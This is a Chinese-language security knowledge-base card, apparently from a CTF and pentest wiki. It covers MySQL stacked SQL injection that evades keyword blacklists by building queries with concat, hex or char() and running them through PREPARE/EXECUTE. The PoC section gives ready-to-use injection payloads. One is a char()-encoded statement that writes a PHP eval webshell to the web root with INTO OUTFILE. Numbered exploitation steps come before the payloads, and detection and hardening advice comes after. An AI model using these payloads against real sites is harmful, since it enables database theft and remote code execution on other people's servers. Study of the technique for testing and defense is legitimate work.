---
id: web-generic-sqli-mysql-stacked-prepare-execute-hex-char-keyword-bypass
title: MySQL 堆叠注入关键字被过滤：SET @a 配合 PREPARE/EXECUTE 用 concat/hex/char 拼出 SELECT 执行
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-stacked-prepare-execute-hex-char-keyword-bypass
aliases:
- PREPARE EXECUTE 绕过关键字
- set @a=0x 十六进制预处理
- char() 拼接 SQL 绕过
- MySQL 预处理注入
- stacked prepare 写 webshell
- select 被过滤绕过
tags:
- sqli
- mysql
- stacked-query
- prepare
- hex
- char
- waf-bypass
- outfile
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V859
  verified_at: '2026-11-16T13:00:07+08:00'
  notes: 已对照原文10042全文核对『堆叠注入时利用 MySql 预处理』一节：concat 分片 sEt @a=concat("sel","ect flag from flag_here");PRepare hello from @a;execute hello; 十六进制 0x73686F7720646174616261736573=show databases、char() 多参拼接（无需 concat）三条 PoC 与原文逐字一致；char() 解码为 select '<?php eval($_POST[whoami]);?>' into outfile '/var/www/html/favicon/shell.php' 核对无误；触发条件（mysqli_multi_query 多语句、FILE 权限）与原文相符。dedup 首选 stacked rename/alter 与基础堆叠卡均 related，非同一链。未验证点：未实机复跑，原文仅给出语句与 MySQL 回显。
---

## 一句话结论

在支持堆叠注入的前提下，如果 `select`、`rename`、`alter`、`handler` 等关键字被过滤，可用 MySQL 用户变量 + 预处理语句绕过：`SET @a=concat("sel","ect flag from flag_here"); PREPARE hello FROM @a; EXECUTE hello;`，或用 `SET @a=0x<hex>;`、`SET @a=char(...);` 等价的十六进制/字符编码形式拼出被过滤的语句再执行；`char()` 版本还能拼出 `select '<?php ...?>' into outfile '/path/shell.php'` 写入 webshell。

## 原理

- **预处理语句从用户变量执行**：MySQL 支持 `PREPARE stmt FROM @var` 把用户变量内容作为 SQL 语句编译执行，`@var` 可用 `SET` 任意赋值。过滤器只看到 `SET/PREPARE/EXECUTE` 与看起来无害的拼接函数，真正被过滤的关键字（`select` 等）在运行时才还原。
- **三种构造方式**：
  1. `concat` 分片：`concat("sel","ect flag from flag_here")`，把关键字拆成多段字符串，任何黑名单都匹配不到完整词；可再配合大小写（`sEt`、`PRepare`）绕过大小写敏感规则。
  2. 十六进制：`select hex('show databases')` 得 `0x73686F...`，`SET @a=0x73686F...` 赋值为原字符串字节。
  3. `char()`：`char(115,101,108,...)` 按 ASCII 码拼出字符串；`char()` 多参数本身具有连接效果，可不再套 `concat`。
- **为什么能成**：过滤发生在输入层、预处理执行发生在数据库层；只要堆叠（multi-statement）与 `SET/PREPARE/EXECUTE` 未被禁用，编码后的语句就能绕过基于关键字扫描的 WAF/黑名单。
- **扩展**：把 `select '<?php eval($_POST[whoami]);?>' into outfile '/var/www/html/favicon/shell.php'` 用 `char()` 编码，可绕开对 `select`/`outfile` 等关键字的过滤写入 webshell（需要 FILE 权限与可写目录）。

## 触发条件

- 后端支持多语句执行（如 `mysqli_multi_query()`、未禁用多语句的 PDO），分号可控。
- 目标使用了基于关键字（select/rename/alter/handler 等）的黑名单/WAF，但未拦截 `SET`、`PREPARE`、`EXECUTE`、`concat`、`char`、十六进制字面量。
- 数据库账号拥有执行语句的权限；写 webshell 需要 FILE 权限和可写 web 目录。

## 利用步骤

1. 确认堆叠：`?id=1';select sleep(3);--+` 观察延迟。
2. 若 `select` 等被过滤，先探测 `set`/`prepare`/`execute`/`concat`/`char` 是否可用。
3. 用 concat/hex/char 构造目标语句，`PREPARE`+`EXECUTE` 执行；读数据时注意只有第一个结果集回显，可把查询结果写表或配合后续查询验证。
4. 需要落盘时，用 `char()` 拼出 `select ... into outfile ...` 写入 webshell。

## PoC

```sql
-- concat 分片 + 大小写混淆
1';sEt @a=concat("sel","ect flag from flag_here");PRepare hello from @a;execute hello;#

-- 十六进制编码整句
1';sEt @a=0x73686F7720646174616261736573;PRepare hello from @a;execute hello;#
-- 0x73686F7720646174616261736573 = "show databases"

-- char() 拼接（无需 concat）
set @sql=char(115,101,108,101,99,116,32,39,60,63,112,104,112,32,101,118,97,108,40,36,95,80,79,83,84,91,119,104,111,97,109,105,93,41,59,63,62,39,32,105,110,116,111,32,111,117,116,102,105,108,101,32,39,47,118,97,114,47,119,119,119,47,104,116,109,108,47,102,97,118,105,99,111,110,47,115,104,101,108,108,46,112,104,112,39,59);
prepare s1 from @sql;execute s1;
-- 解码后为: select '<?php eval($_POST[whoami]);?>' into outfile '/var/www/html/favicon/shell.php';
```

## 变体与关联

- 基础堆叠链：[[web-generic-sqli-stacked-query-statement-chaining]]（分号追加 UPDATE/INSERT/DDL）、[[web-generic-sqli-stacked-rename-table-column-adapt-fixed-query]]（rename/alter 改表结构适配固定查询）、[[web-generic-sqli-360webscan-stacked-outfile-webshell]]（堆叠 outfile 写马）。
- MariaDB 的同类动态执行原语：[[web-generic-sqli-mariadb-execute-immediate-base64-blacklist-bypass]]（EXECUTE IMMEDIATE + base64 绕过）。
- 变体：hex/char 也可用于绕过对 `information_schema`、`load_file`、`outfile` 等词的过滤；union 场景下同样可把整段子查询编码后拼接执行。

## 检测与防御

- 修复：应用层使用参数化查询；禁用多语句（PDO `MYSQL_ATTR_MULTI_STATEMENTS=false`、避免 `mysqli_multi_query`）。
- 检测：请求中出现 `prepare`、`execute`、`set @`、`0x[0-9a-f]{20,}`、`char(` 与 SQL 注释符组合；WAF 需在解码/还原后匹配关键字，而非只看原始串。
- 加固：数据库账号最小权限（撤销 FILE）、关闭多语句、监控 `PREPARE`/`EXECUTE` 语句审计日志、严格模式与错误不回显。
